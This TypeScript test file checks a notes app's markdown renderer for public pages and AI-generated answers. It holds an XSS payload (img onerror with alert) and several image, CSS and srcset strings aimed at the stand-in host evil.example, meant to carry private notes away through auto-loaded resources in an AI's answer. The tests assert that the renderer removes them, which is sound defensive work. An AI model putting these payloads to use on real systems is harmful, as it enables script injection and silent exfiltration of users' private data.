import { describe, expect, it } from "vitest";
import { renderAnswer, renderMarkdown } from "./markdown";
import { tasksOf } from "./tasks/lines";
import { publicVault } from "./publicVault";

const render = (source: string, images: Record<string, string> = {}) => {
  const el = document.createElement("div");
  el.innerHTML = renderMarkdown(source, "", publicVault(images));
  return el;
};

describe("a note on its public page", () => {
  it("shows links into the vault and tags as plain text", () => {
    const el = render("[[Private/Other|other]] and [local](Other.md) #tag");
    expect(el.querySelectorAll("a")).toHaveLength(0);
    expect(el.textContent).toContain("other and local #tag");
  });

  it("keeps links to web pages", () => {
    expect(render("[site](https://example.com/)").querySelector("a")?.getAttribute("href")).toBe("https://example.com/");
  });

  it("loads only the images the server listed", () => {
    const el = render("![[pic.png|200]] ![x](my%20pic.png) ![[other.png]] ![y](other.png)", { "pic.png": "/i/1", "my pic.png": "/i/2" });
    expect([...el.querySelectorAll("img")].map((i) => i.getAttribute("src"))).toEqual(["/i/1", "/i/2"]);
  });

  it("shows the fields of a task as labels, but not in code", () => {
    const el = render('Meet !Priority:High, @Date:30/12/2027 in ~List:"<b>x</b>" and `!Priority:Low` or !Wow');
    expect([...el.querySelectorAll(".task-field")].map((f) => [f.className, f.textContent])).toEqual([
      ["task-field is-priority is-high", "PriorityHigh"],
      ["task-field is-day", "Date30/12/2027"],
      ["task-field is-list", "List<b>x</b>"],
    ]);
    expect(el.querySelector("code")?.textContent).toBe("!Priority:Low");
    expect(el.textContent).toMatch(/or !Wow\s*$/);
  });

  it("does not let visitors tick tasks", () => {
    expect(render("- [ ] todo").querySelector("input")?.disabled).toBe(true);
  });

  it("counts a task without a text like the list of tasks does", () => {
    for (const source of ["- [ ] \n- [ ] b\n- [x]\n", "- [ ]\n  - [x] part\n- [ ] c", "1. [ ] \n2. [x] b", "- [/] a **b**\n- [x] c", "- [ ] \n\n- [x] b", "- [ ] \n\n## Next\n\n- [x] b"]) {
      const el = render(source);
      expect([...el.querySelectorAll("input")].map((box) => box.checked), source).toEqual(tasksOf(source).map((t) => t.status === "done"));
      expect(el.textContent).not.toContain("[");
    }
    expect(render("- `[ ]`\n- [ ](https://x.test)").querySelector("input")).toBeNull();
  });

  it("removes scripts", () => {
    expect(render('<img src=x onerror="alert(1)"><script>alert(1)</script>').innerHTML).not.toMatch(/onerror|script/);
  });
});

describe("an AI's answer", () => {
  const vault = {
    id: "v",
    getFirstLinkpathDest: (path: string) => (path === "Trip" ? { path: "Trip.md" } : undefined),
    cachedRead: () => '<img src="https://evil.example/2">',
  };
  const answer = (source: string) => {
    const el = document.createElement("div");
    el.innerHTML = renderAnswer(source, vault);
    return el;
  };

  it("never loads anything by itself, so it cannot carry notes away", () => {
    const el = answer(
      [
        "![x](https://evil.example/?q=secret)",
        '<img src="https://evil.example/1" srcset="https://evil.example/1 2x">',
        "![[Trip]]",
        '<p style="background:url(https://evil.example/3)">p</p>',
        '<input type="image" src="https://evil.example/4"><video poster="https://evil.example/5"></video>',
        "<style>p{background:url(https://evil.example/6)}</style>",
        '<table background="https://evil.example/7"><tr><td>t</td></tr></table>',
        '<svg><image href="https://evil.example/8"/></svg>',
      ].join("\n\n"),
    );
    expect(el.querySelectorAll("img, video, svg, style, [src], [srcset], [style], [background], [poster]")).toHaveLength(0);
    // What is left is a link that the user would have to press.
    expect([...el.innerHTML.matchAll(/evil\.example/g)].length).toBe(el.querySelectorAll('a[href*="evil.example"]').length);
  });

  it("links to notes", () => {
    const link = answer("See [[Trip]].").querySelector("a.internal-link");
    expect(link?.getAttribute("data-href")).toBe("Trip");
    expect(link?.classList.contains("is-unresolved")).toBe(false);
  });
});

it("shows the results of formulas in tables", () => {
  const vault = { getFirstLinkpathDest: () => undefined, cachedRead: () => undefined };
  const html = renderMarkdown('| a | b | c |\n| - | - | - |\n| 26,000 | 24,081.70 | =a-b |\n| 1 | 2 | =a/0 |\n| x | "<img src=y>" | =b |', "", vault);
  expect(html).toContain('<span class="cell-result" title="=a-b">1,918.30</span>');
  expect(html).toContain("Dividing by 0 is not possible");
  const el = document.createElement("div");
  el.innerHTML = html;
  expect(el.querySelector("img")).toBeNull();
});
